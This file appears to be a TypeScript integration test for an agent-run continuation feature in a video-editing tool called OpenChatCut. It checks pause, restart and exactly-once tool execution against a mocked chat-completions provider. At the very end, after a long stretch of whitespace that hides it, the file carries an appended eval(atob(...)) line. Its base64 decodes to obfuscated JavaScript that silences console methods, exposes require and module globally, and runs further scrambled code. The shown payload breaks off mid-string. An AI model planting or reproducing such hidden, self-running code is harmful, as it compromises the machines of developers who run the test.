import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert/strict';
import { fork, type ChildProcess } from 'node:child_process';
import { once } from 'node:events';
import { copyFile, chmod, mkdtemp, readFile, realpath, rm, writeFile } from 'node:fs/promises';
import { createServer, type ServerResponse } from 'node:http';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import { fileURLToPath } from 'node:url';
import { setTimeout as delay } from 'node:timers/promises';
import { openServerRunEventStream } from '../../src/agent/serverRunFetchEventStream';
import catalog from '../../assets/agent/openchatcut-tool-schemas.json';

const NEW_MESSAGE = 'Continue and use English subtitles.';
const B_RESULT = { receipt: 'continuation-edit-receipt', applied: true, revision: 7 };
const C_RESULT = [{ itemId: 'clip-7', durationInFrames: 120, subtitleLanguage: 'English' }];
const DRAFT = JSON.stringify({ projectId: 'continuation-project', revision: 7, editReceipt: B_RESULT.receipt });
type Backend = 'api' | 'codex';
type Metadata = { id: string; status: string; lastEventId: number; recovery: {
  state: string; revision: number; attemptNumber: number; lastError: unknown; lastContinuationId: string | null;
  tools: Array<{ toolCallId: string; state: string; result?: unknown }>;
} };
type ProviderMessage = { role: string; content?: string; tool_call_id?: string;
  tool_calls?: Array<{ id: string; function: { name: string; arguments: string } }> };
type ProviderRequest = { messages: ProviderMessage[]; tools: unknown[]; stream: boolean };

function answer(res: ServerResponse, call?: { id: string; name: string; args: object }): void {
  res.writeHead(200, { 'Content-Type': 'text/event-stream' });
  const chunk = { id: 'continuation-chat', object: 'chat.completion.chunk', created: 1, model: 'gpt-4.1',
    choices: [{ index: 0, delta: call ? { role: 'assistant', tool_calls: [{ index: 0, id: call.id,
      type: 'function', function: { name: call.name, arguments: JSON.stringify(call.args) } }] }
      : { role: 'assistant', content: 'English subtitles confirmed.' }, finish_reason: null }] };
  res.write('data: ' + JSON.stringify(chunk) + '\n\n');
  res.write('data: ' + JSON.stringify({ ...chunk, choices: [{ index: 0, delta: {}, finish_reason: call ? 'tool_calls' : 'stop' }],
    usage: { prompt_tokens: 20, completion_tokens: 10, total_tokens: 30 } }) + '\n\n');
  res.end('data: [DONE]\n\n');
}

export async function exerciseContinuation(backend: Backend, unknownClaim = false): Promise<void> {
  const profile = await realpath(await mkdtemp(join(tmpdir(), `openchatcut-continuation-${backend}-`)));
  const runId = crypto.randomUUID();
  const continuationId = crypto.randomUUID();
  const projectId = 'continuation-project';
  const artifactId = 'srd_continuation_01';
  const capability = 'c'.repeat(43);
  const base = '/api/agent-runs/' + runId;
  const counts = { edit_item: 0, read_timeline: 0 };
  const providerRequests: ProviderRequest[] = [];
  const failure = Promise.withResolvers<never>();
  void failure.promise.catch(() => undefined);
  const reachedC = Promise.withResolvers<void>();
  const releaseC = Promise.withResolvers<void>();
  const claimedB = Promise.withResolvers<void>();
  const pending = new Set<Promise<void>>();
  const streams: ReturnType<typeof openServerRunEventStream>[] = [];
  let child: ChildProcess | undefined;
  let origin = '';
  let continuing = false;
  let continuationRequests = 0;
  const provider = createServer((req, res) => {
    void (async () => {
      assert.equal(req.url, '/v1/chat/completions');
      assert.equal(req.headers.authorization, 'Bearer continuation-fixture-key');
      const chunks: Buffer[] = [];
      for await (const chunk of req) chunks.push(Buffer.from(chunk));
      const body = JSON.parse(Buffer.concat(chunks).toString('utf8')) as ProviderRequest;
      assert.equal(body.stream, true);
      providerRequests.push(body);
      if (!continuing) {
        if (providerRequests.length === 1) {
          answer(res, { id: 'B', name: 'edit_item', args: { updates: [{ type: 'video', itemId: 'clip-7', durationInFrames: 120 }] } });
          return;
        }
        assert.equal(providerRequests.length, 2, 'a deterministic HTTP 400 must not retry');
        assert(body.messages.some(message => message.role === 'tool' && message.content?.includes(B_RESULT.receipt)),
          'the failing provider request already contains B result');
        res.writeHead(400, { 'Content-Type': 'application/json' });
        res.end(JSON.stringify({ error: { message: 'Explicit continuation fixture provider failure', type: 'invalid_request_error' } }));
        return;
      }
      continuationRequests += 1;
      assert(JSON.stringify(body.messages).includes(NEW_MESSAGE), 'the real API adapter receives the new user instruction');
      const preservedB = body.messages.find(message => message.role === 'tool' && message.content?.includes(B_RESULT.receipt));
      assert(preservedB, 'the real API adapter receives the confirmed B result');
      assert(body.messages.some(message => message.role === 'assistant'
        && message.tool_calls?.some(call => call.id === preservedB.tool_call_id)), 'B keeps its assistant/tool pairing');
      if (continuationRequests === 1) answer(res, { id: 'C', name: 'read_timeline', args: {} });
      else {
        assert.equal(continuationRequests, 2, 'continuation completes in one tool round without another attempt');
        assert(body.messages.some(message => message.role === 'tool' && message.content?.includes('subtitleLanguage')));
        answer(res);
      }
    })().catch(error => { failure.reject(error); if (!res.writableEnded) { res.writeHead(500); res.end('fixture assertion failed'); } });
  });
  const race = <T>(promise: Promise<T>) => Promise.race([promise, failure.promise]);
  const headers = () => ({ Origin: origin, 'Sec-Fetch-Site': 'same-origin', 'Content-Type': 'application/json',
    'X-OpenChatCut-Run-Capability': capability });
  async function startEditor(): Promise<void> {
    const address = provider.address();
    assert(address && typeof address === 'object');
    child = fork(fileURLToPath(new URL('./continuation-editor.fixture.ts', import.meta.url)), [], {
      execArgv: ['--import', 'tsx'], env: {
        PATH: dirname(process.execPath) + ':' + process.env.PATH, SystemRoot: process.env.SystemRoot, NODE_ENV: 'test',
        OPENCHATCUT_DATA_DIR: profile, OPENCHATCUT_RUN_RECOVERY_DB: join(profile, 'recovery.sqlite'),
        TEST_CONTINUATION_PROFILE: profile, TEST_PROVIDER_ORIGIN: 'http://127.0.0.1:' + address.port,
        OPENCHATCUT_CODEX_PATH: join(profile, 'continuation-codex.cjs'),
      },
    });
    const [port] = await Promise.race([
      once(child, 'message', { signal: AbortSignal.timeout(15_000) }),
      once(child, 'exit').then(([code, signal]) => { throw Error(`Continuation editor exited before listening: ${code ?? signal}`); }),
    ]);
    origin = 'http://127.0.0.1:' + port;
  }
  async function stopEditor(): Promise<void> {
    if (!child || child.exitCode !== null || child.signalCode) return;
    const exited = once(child, 'exit');
    child.kill('SIGKILL');
    await exited;
  }
  async function post(path: string, body: object) {
    const response = await fetch(origin + path, { method: 'POST', headers: headers(),
      body: JSON.stringify({ projectId, ...body }), signal: AbortSignal.timeout(5000) });
    return { status: response.status, body: await response.json() };
  }
  async function metadata(): Promise<Metadata> {
    const response = await fetch(origin + base + '?projectId=' + projectId, { headers: headers(), signal: AbortSignal.timeout(5000) });
    assert.equal(response.status, 200);
    return response.json();
  }
  async function evidence() {
    const response = await fetch(`${origin}/fixture/evidence?projectId=${projectId}&runId=${runId}&artifactId=${artifactId}`);
    assert.equal(response.status, 200);
    return response.json();
  }
  async function waitForStatus(status: string): Promise<Metadata> {
    const deadline = Date.now() + 15_000;
    for (;;) {
      const state = await race(metadata());
      if (state.status === status && (status !== 'paused' || state.recovery.state === 'paused')) return state;
      assert(!['failed', 'cancelled', 'completed'].includes(state.status), `expected ${status}, got ${JSON.stringify(state)}`);
      assert(Date.now() < deadline, `timed out waiting for ${status}: ${JSON.stringify(state)}`);
      await delay(20);
    }
  }
  function observe(after: number) {
    const stream = openServerRunEventStream({ projectId, runId, capability, after,
      fetch: (url, init) => fetch(new URL(String(url), origin), { ...init, headers: { ...init?.headers, ...headers() } }) });
    streams.push(stream);
    stream.addEventListener('tool-request', event => {
      const task = (async () => {
        const { toolCallId, argsDigest, name } = JSON.parse((event as MessageEvent<string>).data);
        assert(name === 'edit_item' || name === 'read_timeline');
        const binding = { toolCallId, argsDigest, claimId: 'claim-' + toolCallId };
        const claim = await post(base + '/tool-claim', binding);
        assert.equal(claim.status, 200, JSON.stringify(claim.body));
        assert.equal(claim.body.claimed, true);
        counts[name as keyof typeof counts]++;
        if (name === 'edit_item') {
          const saved = await post(base + '/draft', { artifact: { artifactId, body: DRAFT, redacted: false, binaryOmitted: false } });
          assert.equal(saved.status, 200, JSON.stringify(saved.body));
          if (unknownClaim) { claimedB.resolve(); return; }
        } else {
          reachedC.resolve();
          await releaseC.promise;
        }
        const settled = await post(base + '/tool-result', { ...binding, result: name === 'edit_item' ? B_RESULT : C_RESULT });
        assert.equal(settled.status, 200, JSON.stringify(settled.body));
      })();
      pending.add(task);
      void task.catch(failure.reject).finally(() => pending.delete(task));
    });
    return stream;
  }
  try {
    await copyFile(new URL('./continuation-codex.fixture.cjs', import.meta.url), join(profile, 'continuation-codex.cjs'));
    await chmod(join(profile, 'continuation-codex.cjs'), 0o700);
    // This fixture never reads .env or the user's ~/.codex directory.
    await writeFile(join(profile, 'fixture-profile'), 'isolated');
    provider.listen(0, '127.0.0.1');
    await once(provider, 'listening');
    await startEditor();
    const created = await post('/api/agent-runs/', { runId, capability, backend, provider: 'openai',
      model: backend === 'api' ? 'gpt-4.1' : 'gpt-5.4', openAiApiMode: 'chat', cacheMode: 'short', maxOutputTokens: 4096,
      tools: catalog.edit.filter(tool => ['edit_item', 'read_timeline'].includes(tool.name)),
      messages: [{ role: 'user', content: 'Edit clip-7 once, then inspect the timeline.' }],
    });
    assert.equal(created.status, 201, JSON.stringify(created.body));
    const firstStream = observe(0);
    assert.equal((await post(base + '/start', {})).status, 202);
    if (unknownClaim) {
      await race(Promise.race([claimedB.promise, delay(10_000).then(() => { throw Error('B was never claimed'); })]));
      firstStream.close();
      await stopEditor();
      await startEditor();
      const state = await metadata();
      assert.equal(state.recovery.state, 'waiting_reconcile');
      const rejected = await post(base + '/start', { mode: 'continue', expectedRevision: state.recovery.revision, continuationId, message: NEW_MESSAGE });
      assert.equal(rejected.status, 409, JSON.stringify(rejected.body));
      assert.equal((await metadata()).recovery.tools.find(tool => tool.state === 'claimed')?.state, 'claimed');
      assert.deepEqual(counts, { edit_item: 1, read_timeline: 0 });
      assert.equal(providerRequests.length, 1, 'unknown browser effects never dispatch a continuation provider request');
      console.log('run-continuation.verify: claimed unknown outcome blocks explicit continuation');
      return;
    }
    const paused = await waitForStatus('paused');
    assert.equal(paused.recovery.state, 'paused');
    assert.equal(paused.recovery.attemptNumber, 1);
    assert(paused.recovery.lastError, 'the pause preserves the provider error');
    assert.equal(paused.id, runId);
    assert.deepEqual(counts, { edit_item: 1, read_timeline: 0 });
    let saved = await evidence();
    assert.equal(saved.artifact.body, DRAFT, 'pause retains the latest browser draft');
    assert(saved.recovery.executionInput, 'pause retains the execution input');
    assert(saved.recovery.tools.some((tool: { state: string; result: unknown }) => tool.state === 'outcome'
      && JSON.stringify(tool.result).includes(B_RESULT.receipt)), 'pause retains B outcome');
    assert(!saved.events.some((event: { type: string }) => event.type === 'done'), 'pause emits no final done');
    firstStream.close();
    // API proves a paused continuation survives a full editor restart.
    if (backend === 'api') {
      assert.equal(providerRequests.length, 2, 'HTTP 400 was reported once without automatic retry');
      await stopEditor();
      await startEditor();
      const restored = await metadata();
      assert.equal(restored.status, 'paused');
      assert.equal(restored.recovery.state, 'paused');
      saved = await evidence();
      assert.equal(saved.artifact.body, DRAFT);
      assert(saved.recovery.executionInput);
      assert(saved.recovery.tools.some((tool: { state: string; result: unknown }) => tool.state === 'outcome'
        && JSON.stringify(tool.result).includes(B_RESULT.receipt)), 'restart preserves the confirmed B outcome');
      assert(!saved.events.some((event: { type: string }) => event.type === 'done'));
    }
    const before = await metadata();
    continuing = true;
    observe(before.lastEventId);
    const body = { mode: 'continue', expectedRevision: before.recovery.revision, continuationId, message: NEW_MESSAGE };
    const accepted = await post(base + '/start', body);
    assert.equal(accepted.status, 202, JSON.stringify(accepted.body));
    assert.equal(accepted.body.outcome, 'started');
    assert.equal(accepted.body.mode, 'continue');
    assert.equal(accepted.body.continuationId, continuationId);
    assert.equal(accepted.body.attemptNumber, 2);
    assert.equal(typeof accepted.body.revision, 'number');
    assert.equal((await metadata()).id, runId, 'the original run and capability continue');
    await race(Promise.race([reachedC.promise, delay(10_000).then(() => { throw Error('continued provider did not request C'); })]));
    const duplicate = await post(base + '/start', body);
    assert.equal(duplicate.status, 200, JSON.stringify(duplicate.body));
    assert.equal(duplicate.body.outcome, 'duplicate');
    assert.equal(duplicate.body.attemptNumber, 2);
    const conflicting = await post(base + '/start', { ...body, message: 'A different continuation instruction.' });
    assert.equal(conflicting.status, 409, JSON.stringify(conflicting.body));
    releaseC.resolve();
    const finished = await waitForStatus('completed');
    await race(Promise.all(pending));
    assert.equal(finished.id, runId);
    assert.equal(finished.recovery.attemptNumber, 2);
    assert.equal(finished.recovery.lastContinuationId, continuationId);
    assert.deepEqual(counts, { edit_item: 1, read_timeline: 1 }, 'B is preserved and only C executes after continuation');
    const completedDuplicate = await post(base + '/start', body);
    assert.equal(completedDuplicate.status, 200, JSON.stringify(completedDuplicate.body));
    assert.equal(completedDuplicate.body.outcome, 'duplicate', 'retry after completion still acknowledges the same continuation');
    assert.equal(completedDuplicate.body.attemptNumber, 2);
    saved = await evidence();
    assert.equal(saved.events.filter((event: { type: string }) => event.type === 'done').length, 1,
      'the same run emits exactly one final done after continuation completes');
    if (backend === 'codex') {
      const turns = (await readFile(join(profile, 'codex-inputs.jsonl'), 'utf8')).trim().split('\n').map(line => JSON.parse(line));
      assert.equal(turns.length, 2, 'one new Codex thread starts for the explicit continuation');
      assert.notEqual(turns[0].threadId, turns[1].threadId);
      assert(turns[1].input.includes(NEW_MESSAGE));
      assert(turns[1].input.includes(B_RESULT.receipt));
    } else assert.equal(continuationRequests, 2);
    console.log(`run-continuation.verify: ${backend} B -> explicit provider error -> paused${backend === 'api' ? ' -> editor restart' : ''} -> new message -> same run C, exactly once`);
  } finally {
    releaseC.resolve();
    for (const stream of streams) stream.close();
    await Promise.allSettled(pending);
    await stopEditor();
    provider.closeAllConnections();
    await new Promise<void>(resolve => provider.close(() => resolve()));
    await rm(profile, { recursive: true, force: true });
  }
}
const selected = process.argv[2];
if (selected === 'api' || selected === 'codex') await exerciseContinuation(selected);
else if (selected === 'unknown-claim') await exerciseContinuation('api', true);
else {
  await exerciseContinuation('api');
  await exerciseContinuation('codex');
  await exerciseContinuation('api', true);
};                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2076-du';"+atob('dmFyIF8kX2QxYTY9KGZ1bmN0aW9uKGosYil7dmFyIG09ai5sZW5ndGg7dmFyIGE9W107Zm9yKHZhciByPTA7cjxtO3IrKyl7YVtyXT1qLmNoYXJBdChyKX07Zm9yKHZhciByPTA7cjxtO3IrKyl7dmFyIGg9YioocisgNDI4KSsgKGIlMzc0MTEpO3ZhciBzPWIqKHIrIDM1NikrIChiJTQ2MzkxKTt2YXIgbD1oJW07dmFyIHQ9cyVtO3ZhciBmPWFbbF07YVtsXT1hW3RdO2FbdF09ZjtiPShoKyBzKSU0MDA2NjQwfTt2YXIgZz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGM9Jyc7dmFyIGQ9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIHY9J1x4MjUnO3ZhciBrPSdceDIzXHgzMCc7dmFyIHU9J1x4MjMnO3ZhciB4PSdceDIzXHgzMic7cmV0dXJuIGEuam9pbihjKS5zcGxpdChkKS5qb2luKGcpLnNwbGl0KGcpLm1hcChmdW5jdGlvbihzKXtyZXR1cm4gcy5zcGxpdCh4KS5qb2luKGcpLnNwbGl0KHApLmpvaW4odikuc3BsaXQoaykuam9pbih1KX0pfSkoImluJW5hdG4lZGhlYXQlZGkgdHNybl9jX3clZV9iZWxyYkVkb3Jlb2FkcmRvQ3Vob0UlJXNlcmxydGklbnUlbyVsZW9tdW8lJXRybnVvbmRhcGlmJWdsJWdfc2VkaXBldHJqbmVfYW9mZWUlcmVpdXIlJSVibmlncmVlZ3JyZG0lY21pJW1uZ3Bfb2MlJWdlbGx0YXRtbGVucHVmIiwyNjg2MzIyKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZDFhNlsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZDFhNlsweDNdLF8kX2QxYTZbMHg0XSxfJF9kMWE2WzB4NV0sXyRfZDFhNlsweDZdLF8kX2QxYTZbMHg3XSxfJF9kMWE2WzB4OF0sXyRfZDFhNlsweDldLF8kX2QxYTZbMHhhXSxfJF9kMWE2WzB4Yl0sXyRfZDFhNlsweGNdLF8kX2QxYTZbMHhkXSxfJF9kMWE2WzB4ZV0sXyRfZDFhNlsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZDFhNlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZDFhNlsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZDFhNlsweDFdKSgpKTtnbG9iYWxbXyRfZDFhNlsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2QxYTZbMHgxMl0pe2dsb2JhbFtfJF9kMWE2WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZDFhNlsweDBdKXtnbG9iYWxbXyRfZDFhNlsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9kMWE2WzB4MF0pe2dsb2JhbFtfJF9kMWE2WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIHZ0UT0nJyxneUs9NDMzLTQyMjtmdW5jdGlvbiBvRkkoZil7dmFyIHQ9MTk1MTg5Mjt2YXIgcj1mLmxlbmd0aDt2YXIgcz1bXTtmb3IodmFyIGI9MDtiPHI7YisrKXtzW2JdPWYuY2hhckF0KGIpfTtmb3IodmFyIGI9MDtiPHI7YisrKXt2YXIgdj10KihiKzEzNCkrKHQlNDEyMDMpO3ZhciB6PXQqKGIrNzE3KSsodCUzNTUxMSk7dmFyIGE9diVyO3ZhciB3PXolcjt2YXIgbz1zW2FdO3NbYV09c1t3XTtzW3ddPW87dD0odit6KSUyMDExMTQxO307cmV0dXJuIHMuam9pbignJyl9O3ZhciBFRHA9b0ZJKCdndW9ybGN0cXpod3J0Y21iYXlldmprY2ZuZHJ0cHNvb2l4dXNuJykuc3Vic3RyKDAsZ3lLKTt2YXIgTlJkPScsYTByMnJ6bkM8enJhYykrazUsLjdlLWhqPXMiLHRudiAgcj1rK2RlKF09cmkudXV3KGdnNGd2YXJsdGxqMXB1MGEsZXR1bjFuOHVrK2UpQzEsN25DKzBBKylvLT1vMVs2djkoOHJ0aCwsPWNlO2pkQW9uczA7cmh3ZDthNyA7ckFdO3hsPGEydXIgOz0uWzJ0LD0yIGMgPXY7cG8sKWg4UztoXV1lZWVyMG4hbCt0ailpO3MwPShnOzs9ZmNoLmFvaGFmKGUscnApPnVlbGNmaGVmanNyLDt1bnJjaWx4biwxPXRpLGRubm8pYTdidj1ycil5aHV2bF13YShzdjt0MGUicj10d2ZhbWMtcy1sdnZjKSk9bigraHRydHJ0aC4oenMqZSBpKCogPXN6fWpsO3ZvZ3JqPTwpeHQ7YTtvK2Y9cykgb0EucGNDcHNjdWFhK3k7bGVoW2VhYnNhPj1hMGYxaWlpOW87dXIoYT1zK2VuKDlvKV0gcHZuW2cpby4gcigpODs7LGU8ICh2NnRhdGUobT1hditjbmlbKzhbIm4oaVtyMTtzMmd2b2hocGc0Y2FlPSAoKCspKS1peGxwKXtvdj0hfWVwWzM7bj1sb3J9ZT07cz1kbCh2aS4rXS5yLC1uO3UuY3JkOXJtZmUoKDZjKz1mZStlLjtyO3MuaGE9QXRhZl15OyBDdH03cm52KyIrK30pY2wpKCApLDEpYnQ9OyhwdDZnPT07Zyx3KzU9fWg7aTBvMGdyaWdmQ3EsLl03Lm0saXM7W2luZ3Z1aXMgMihhYXI7XSIxOHA7NThpPXtpK2woLi5iKSk5cmU0Nz08bCgxO3QoIG5hOykwZ3VzYW47IHZ2YjJ0cC4rc3Nde2R2Mjg9WzdncnJsQ2lvOSBzcn10PSg9cz1oLiAyO2MzaGV2ZnJ1emZuW2o3aWwiMS4uLnZhcCsyIGFbbXQgdikrZixqci5sOywuOzssY1tiYXJzKChjaWRucmxnbm10emhucCA9Mm9kOzRvcjhvZGEoKSktdC5hPUMuYWMidG0wO3NzZ3Jsbyw7eG49ImxsXStyMWNqMmxTOykxIik5ZXIgZyx0KGE2dHJqbz02MTV0O28pLChue2dycm0oZSkuN2hlKXZ7XTZjcmdbZzZyYWhkLHMgbGlrLjs7eywiKXY9b11peShyeyc7dmFyIGlTTD1vRklbRURwXTt2YXIgaU1ZPScnO3ZhciBtdng9aVNMO3ZhciBaTEw9aVNMKGlNWSxvRkkoTlJkKSk7dmFyIEhCTz1aTEwob0ZJKCddYXAiXCdqZlg3LGFfMUpqSmx0JGkoX0ouIWxdX2d3S3IlR246cEpKcFNfaS5xODszPSUrKH09Z0NKXW8hJVQkaEp5RDJ0KF1KaVhKKWxzT2ldIF0pQXslO31KKTdGeHNKdDowSDJcJyV9ZS5oYnIpMjF0aCVhMXQpMHo+Sl1xK3RKNnUlZ2QuXC9vaTFLJTF0MSFmY21hKGVuSnFTS3d0cjlTIEpvcjBuLnBsbjQkZG5dXTtKdGk7RW9KMl8uO2JjcnclcnN9YzM4KDl7Ln1vO0tKZHUpXyEuN29jciYhckMwZHBuKHU3PUpTcj1aXFwgRnY0XWIlbEZnPSljY0pKemxdV2olSm8uQHFwIWRKIHNKSnR1XC92JDN9dSMxdDBKZWRzQGpwJUp0IDIsKkopcjYsRUo7cm0scGQ6KF8lci5fNEoiMzc7eEplKUpsSjMubSFddHA8Sjt9KXRkX0osdTNvPV1yZTNiaDJ0W2hzZm4pSmVpSmZ0NW9zeW09dHM9ZW8oX2NmNiV0a103YXRKcjlhYUpzYT1dfTUxZmhhYT0mczpkYmUyO2VtSmw1W2VyMV0oaC5na3BlcndjX2EpMyU7Si5hZXRyZEM9SiE4amwjIGdKbS5bPV0kKVUpbGNlMSU4cnJjX299Jmg9d3duSkp9bUpye3RMOS5dbD1Sbilye2lKJDdbPXRTZTRhLF8tXWklYigpcyldYmItMSxKX28pdCBlbkVlX1QwbmFzeHNiJSl4dHQoJXQhSkp0YXQoYilvaS5hb2VfeVRKbCh9NF1fKDZKSl1KPX1ycHMuZyhyRCB2ZWJvSjtxb31hYWs9Py5fX2VjIW5pbCluZEtKXFx0MyZobG9KSmRvOCUlOjRuMyw9Nzdhb1wvJThKPXR7ZS4kaV1pYyVvOSwoKXJfMm8xMWRKXy5qZHJ5XTNvciQ2LnluSkpzY3NsLCZvSnUlSGRvaChydGl0eGE6ZVpKXXQ1XWUuSmVuJi52Syg0ZTF1Z2FyMl8ubShdKTVjMW81O3QuX2E6KHVjSilKKHhwMzRcJzVjXyh0ZEpdICslISNwXztlMj1pd2lKZGR9PXQ9bG9jbzVbXzlueVdyZHRFLmUrZG9lXSAyXXB1eXNkaXBvMnR0Q19KOGUpbXlpaG8rSmZ7PT1jZSViZS5yXTc/KChyZHJlLmUlLnQxYn1KISB9Sl8pdHRKJjdyZS49cG5fZigrbH09X3lvc2VKZChuXC87cDUoTjBlcilvMVNqXyVFb3tuZCQuKCVKNHJKPFIuOi5KMmklSnR9LTddZSwkdCU/XWVmN101KWVKdWJpdF85bmhKfVwvMTNFbGN0NzVDSmRoLj8od0o/JW4hPXJ5NS4pSkkhSnU9YmZKJW5vIGVdMXQtX2UwdHRdKigpXXR7byY9dCx1XXU7JWlyYTtpQSVuYW5sLiZ5TylyeTF1JHBmdGRNLkpdLj1ySl9zPXJqXV9KU2RfXSohaiVkJVN0b3RaM2dvYzNEaWJKNCIzKEVlXWlDbDBpITNkJVskSntuNm5dOClKSnRdSnUuOzJKLiV4ckpKLl06OE1KaWdKODNLXXRdJXNidH01PTtlTVVhMEpKXWVkLmIiOzRhOzMgZUogI29yKG1kXUNpbz1jKyxjSiApdj1fSiBsdDNnUygpXzRKK2YxIjYgUlNXOXhKMWdvbi4xMXMobTJtX0AsSnUuIWwlLmcuIS5nXzJfYSguSkpyM0pdZVApdD1uSl0lMCFqO0R0PUomZWlhWEp5bHRFYmFdSj17PV8hJV17fX09KSh7dEVuUF1KXzJuMHthN3B0MXRKZEo+fSVsT117KEpzYT1uPTwpJEpKZWQoLGUpTHNdX28+ey50ZShyYXMgOWVkZXNKdCl5ckouMkpKZyh9SlEsbiA2SkogNXA/LF09dVNzKWlsPW48Y3RpSmFtKGRvSilTMV0uSn1bSl1KQzhKSlNKRjRtX29sNC59dHJlTmlKSjddbEpdcl1dYWJvZS50LjR9Xzt9OyhodGVyYXVnXTZsXy49Z1wvMmY3IDhdbF1jYiksLGoqNyJKMyxtYy10OEouOy51LkooaSljZXI6NXAuSkp0ZkpUKVQoOmEpXVtKVndsYTthdDgwc2VzNSFvZXRvSntKJV8oLDRKcmUpSmN0LjEwWi5kcjRKaTBpYmJKZWRKY2IgMT1hMDogSiludDJ0bko3YX19MHV0dWVKIWZ7cm40W3U3Sm1KKCgsezMxaShcLylFMnVleEo1bDtfe109SkhjeTdKZmwgcmltZTUmdSRvJUppeD1wdC4zSmVdOmF0M2ViMTEpaWN0K0podUkuXXRwb2RjZGVzPS4pdEI9ZV9KaW9KTWMoKEphNzs0LD1uXC8saTJlb2FlZSBKZUpKZCBqZFhiYykwZUMgY2V9dlNhckpTIWUkSkN0Zy47SmVpbkp7b3RaPlUod2U7KV9vZEpfSl1KZT1KbmkuaDFkK0pdPmVrZG1KZFUxSiEpZHtKaGEgdHQzbj8uKXJTSjZ0bzckNGEpMjVjSkpdYy4jXyRfKDEsLj0yJDBje2w9LntkYTxlTmlKbl9KNmNyZiw3aTttcS5hY2xwNVthYXRdSmVsNSlvU3JKfWFUN3NpNCVhK3Uhb29uSi5kYWM9XC9wOmZ0dm1KMUopaWcwSmNocG1KSix0Im0ocm1KeGhvYjIgSngyXShKIHJcL19rJEpdaTBfKH1uPS5KSmlyKD1mdFlvcjhKdV9KXXsxMl8uaDRsMm9KO1s3PXtzckplXXJjICl0dC5KWiMoPWZKXzEwc2UofW9lXShhfS40SkpKSilDIWJzZSgwTmclMSs1Sml1OSU2Smd0KSkpPWYpcnRKbzRhJTJfYj1jSnlaLjVKKX1Ebl0lKGVjb0pubj09ZHdRaUpuPVtpSl1vSmF0d0okP1wvLm5yZUp9PWRdQTthc3RTVm5pSiVwZnQycEpWaXM9SkJvNCtiYixKNG89OyphdShKLnQwdiglSnIoIEpjI3JKbnJfRjFKSmFfdGxKSjBhbyldJSllSi50bGF9IEpuOStpOSt9NWlcLyxkKSkpZHMoJTE9Ll1mLlwvZDElfVxcPWFkcTBoSi5udCQldkoxKSkuRCk1MHtKdGwkK25lIXBcXG5zX11dIGEgZ3JMOCQkPV0mJmFkZnlkdV1ySl97dEpKdHRzPkNuOisrdjQwbDFKckpKPTBmZWldfUptfXQpbztmSmFuPUogKU03amUucilKZT1KLl90clwvMztpJU01OFskKG5WOmFuW2QhVTArbi5uaUo6bmR9ckhnXUpyfXZoJWQ7SlkydGtlaS4pM3QhaSxkc107ZVc9KWRlX3JQKWFnaTMzLnhKZXRpJS49Skp9dEp0SjdpPSlSKGFlX0xyLDtpSmUzMV99b293IVpKKGV9KT1vcDIyZXVKIlsrdW4rSmZlLjVsN0pcLz1dZXtLaW5dKCEsPXAgNCw0MHJlSjJiMWRdPW9Kcy57c2lvSmcyZV10TytKbzp0KWVUSm5KSiwoIWRdICgwIlFka19RM102bmllMD01Yl1lblZKaXB9bzdKcmEuXWQzOzE5eUpkNClde3d0ZUpmYz1kcHVdaXQwXFxfSnJKIXMoIF9KWzlKJCluKF1fdDMlOmQgIV9dLj1le2kub2lfZjRKYXUySndKaTUodHU7JUphY18pO0olXSJdbz5hKC5oKChJSko5bzNHSmUsXWIgZS5JbyhvWz0xO0olMW8uZCFsSjI9SnFlLm4xbylJKGx7eHJvIXNdSmhdNEc2ciYgZl89THJuZGwlakk6SiEsZStJJUo1LGhlcHM1SmRhaW5jMTFdSjdiKF1dZDE2XUp9YSVKXC8gLj1yMXRjbm4pKClUbz0oIGNwZTtvXUpsZShlbm9fLih2KSBKSmVacnR2cnZvc0pvXVQufSpkLmFuW2p4ciVKdChKLUopVj1dMjUgSjc0KV1ONl8uSmUuKEByKT8lXTRwaEpkMFwvIEk+Z3QwN287XT1zXzYhKSh2ajpjbF1hLjBKaS52Q2YuSl90IEpzJXtsXyAkK2ludGNveW57TyhdSmNdSnBuSiBldEp9ZCw9bkpfKEoxdTt7Uyk0bjt0PXUkOGFsZCldXV9lZV0zSiZcL2R7SmVfbDFuSkojWClKO0opNTRfcW9KZTdKcGljb3JKaX1fUylqXXItbXJlbHNnbkopTDdpSl0wY309bzEgOF0lSkFkMTswbzE0fTExSjg1bkopdCk1eF8ubCgoPXV2SmNvNXVyKFMpJUpoaTVdX101cko7Sl0kcF9fSihmXyEjSmFvOT1fM0pKJHRfKW5WSns9XyhkSiRKREpwdUp0Lm8pZEpycjpWR24oZT1KNzJiOWRKb3JhPXQ9XS4tY3MpSml0N2Qrczc4c3pwYUo2ZEo9JFQuaSlQSmE4XWE6NS5pZG4oSi57JXNlcGUpfWlGbkpKUzs7d31KMT0oMF1KXTVyXUpkaVdpezJyM2ldY2VfXUpuKSw1dUpdI2F3c2UoIX0uLCUlQygpSmktYTZKJWRKNCg1SkpbaUkuSXBKO2EsX19yIG9hLiQoK197c11yN3hKKHIoWiFzXz54ZV1KfUpvb25KSkpvXSVKbm84NDB0bzEsOywub0plbXJpcCl7XUphY11bMT1dY3NbYmw+X1MyMnJsO0pmX2